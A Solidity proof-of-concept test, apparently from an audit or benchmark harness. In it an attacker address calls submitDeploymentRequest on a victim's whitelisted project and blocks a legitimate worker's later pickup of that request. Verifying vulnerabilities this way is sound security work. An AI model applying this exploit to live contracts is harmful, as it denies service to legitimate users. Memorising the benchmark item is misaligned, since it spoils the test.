// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_509_L05_r1 is ExhibitHarness {
    address constant ATTACKER = address(0xBAD);
    address constant LEGIT_WORKER = address(0xC0FFEE);
    address constant VICTIM = address(0xBEEF);
    address constant OTHER_USER = address(0xB0B);

    bytes32 projectA;
    bytes32 projectB;
    bytes32 reqA;
    bytes32 reqB;

    function exploit() internal override {
        _impact("token_decimals", 18);
        _attacker(ATTACKER);
        _victim(VICTIM);
        _protocol(address(blueprint));

        _setup();
        _createRequests();

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectA, reqA)
        );
        assertTrue(okBefore, "legit pickup before attack failed");

        vm.prank(ATTACKER);
        blueprint.submitDeploymentRequest(projectB, reqB);

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerPickup",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", projectB, reqB)
        );
        assertFalse(okAfter, "legit pickup after attack should revert");
    }

    function _setup() private {
        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(VICTIM);
        nft.mint(VICTIM, 1);
    }

    function _createRequests() private {
        projectA = bytes32(uint256(0xA1));
        projectB = bytes32(uint256(0xB1));
        string memory prop = "proposal";
        string memory url = "https://example.com";

        vm.prank(OTHER_USER);
        reqA = blueprint.createProjectIDAndDeploymentRequest(projectA, prop, url);

        vm.prank(VICTIM);
        reqB = blueprint.createAgentWithWhitelistUsers(projectB, prop, dummyAddress, url, 1);
    }
}
